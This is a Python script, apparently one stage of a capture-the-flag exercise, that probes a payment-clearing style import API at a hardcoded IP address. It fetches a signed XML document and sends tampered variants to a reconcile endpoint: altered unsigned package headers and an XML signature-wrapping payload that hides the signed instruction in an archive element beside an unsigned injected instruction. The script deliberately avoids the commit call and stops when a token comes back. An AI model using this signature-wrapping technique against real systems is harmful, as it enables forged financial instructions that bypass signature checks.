#!/usr/bin/env python3
"""Stage 13: determine package-binding vs historic-authorization validation order.

Usage: py stage13_record_binding.py 89.108.127.99 8097
       py stage13_record_binding.py --offline original.xml
Only GET signed document + POST reconcile; NEVER calls commit.
No raw XML, cookie or token persisted. Authorized CTF use only.
"""
import argparse
import datetime as dt
import json
import pathlib
import re
import sys
import time
import urllib.error
import urllib.request

SOURCE = '/api/documents/CLR-2610-071.xml'
RECONCILE = '/api/imports/reconcile'
SIGNED = re.compile(rb'<m:Instruction\s+Id="INST-071-A">[\s\S]*?</m:Instruction>')

def replace_once(xml, old, new):
    n = xml.count(old)
    if n != 1:
        raise ValueError(f'Expected exactly one occurrence of {old[:80]!r}, got {n}')
    return xml.replace(old, new, 1)

def variants(original):
    """Change only unsigned headers, or compare an unsigned active batch mismatch."""
    p = b'<m:Package>CLR-2610-071</m:Package>'
    cases = [
        ('original_control', original),
        ('unknown_header_package', replace_once(original, p, b'<m:Package>CLR-2610-999</m:Package>')),
        ('empty_header_package', replace_once(original, p, b'<m:Package></m:Package>')),
        ('missing_header_package', replace_once(original, p, b'')),
    ]
    match = SIGNED.search(original)
    if not match:
        raise ValueError('Signed instruction INST-071-A not found')
    signed = match.group(0)
    old = b'<m:Operations>' + signed + b'</m:Operations>'
    active = (b'<m:Instruction Id="INST-071-PROBE"><m:Batch>CLR-2610-999</m:Batch>'
              b'<m:Account>QA-PREVIEW-ONLY</m:Account><m:Operation>reconcile</m:Operation>'
              b'<m:Amount>0.00</m:Amount><m:Currency>PLN</m:Currency></m:Instruction>')
    changed = replace_once(original, old, b'<m:Operations>' + active + b'</m:Operations>')
    changed = replace_once(changed, b'<m:Extensions/>',
                           b'<m:Extensions><m:Archive>' + signed + b'</m:Archive></m:Extensions>')
    if changed.count(b'Id="INST-071-A"') != 1:
        raise ValueError('Original signed instruction lost or duplicated')
    cases.append(('unsigned_active_batch_mismatch', changed))
    return cases

def filtered_response(raw):
    try:
        o = json.loads(raw.decode('utf-8', 'replace'))
    except ValueError:
        return {'detail': 'Non-JSON response (omitted)'}
    if not isinstance(o, dict):
        return {'detail': 'Unexpected JSON response (omitted)'}
    return {
        'ok': o.get('ok') if isinstance(o.get('ok'), bool) else None,
        'error': str(o.get('error', ''))[:180],
        'detail': str(o.get('detail', ''))[:240],
        'token_returned': bool(o.get('reconciliation_token')),
        'receipt_returned': bool(o.get('receipt_id')),
    }

def request(base, path, body=None):
    headers = {'User-Agent':'Meridian-CTF-Record-Binding/1.0',
               'Accept':'application/json, */*'}
    if body is not None:
        headers['Content-Type'] = 'application/xml'
    req = urllib.request.Request(base + path, data=body, headers=headers,
                                 method='POST' if body is not None else 'GET')
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=16) as r:
            return r.status, r.read(300000)
    except urllib.error.HTTPError as ex:
        return ex.code, ex.read(300000)

def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('host', nargs='?', default='89.108.127.99')
    parser.add_argument('port', nargs='?', type=int, default=8097)
    parser.add_argument('--offline', type=pathlib.Path)
    parser.add_argument('--delay', type=float, default=2.0)
    parser.add_argument('--output', type=pathlib.Path,
                        default=pathlib.Path('meridian_stage13_summary.json'))
    args = parser.parse_args()
    if not re.fullmatch(r'[A-Za-z0-9.-]+', args.host) or not 1 <= args.port <= 65535:
        parser.error('Invalid host or port')
    if not 0 <= args.delay <= 30:
        parser.error('Invalid delay')
    base = f'http://{args.host}:{args.port}'
    if args.offline:
        original = args.offline.read_bytes()
    else:
        try:
            status, original = request(base, SOURCE)
        except Exception as exc:
            print('Source retrieval failed:', exc)
            return 2
        if status != 200:
            print('Source retrieval returned HTTP', status)
            return 2
    if b'<ds:SignatureValue>' not in original:
        print('Missing signature: no POSTs sent.')
        return 2
    try:
        cases = variants(original)
    except ValueError as exc:
        print('Unexpected XML layout:', exc)
        return 2
    if args.offline:
        for name, body in cases:
            print(f'{name:35} XML bytes: {len(body)}'
                  f' signed_ref_count: {body.count(bytes.fromhex("49643d22494e53542d3037312d4122"))}')
        print('Offline check only; no requests made.')
        return 0
    report = {
        'stage': 13, 'utc': dt.datetime.now(dt.timezone.utc).isoformat(),
        'target': f'{args.host}:{args.port}',
        'hypothesis': 'Is missing historic authorization checked before or after package binding?',
        'note': 'No commit requests; raw XML and tokens omitted.', 'results': []
    }
    for i, (name, body) in enumerate(cases):
        if i:
            time.sleep(args.delay)
        try:
            status, raw = request(base, RECONCILE, body)
        except Exception as exc:
            print(name, 'connection failed:', exc)
            break
        detail = filtered_response(raw)
        report['results'].append({'name':name, 'status':status, **detail})
        print(f'{name:35} HTTP {status} {detail.get("detail") or detail.get("error")}')
        if detail.get('token_returned'):
            print('Token returned; stopping WITHOUT commit.')
            break
        if status == 429:
            print('Rate limit, stopping.')
            break
    args.output.write_text(json.dumps(report, ensure_ascii=False, indent=2)+'\n',
                           encoding='utf-8')
    print('Saved summary:', args.output.resolve())
    return 0

if __name__ == '__main__':
    sys.exit(main())
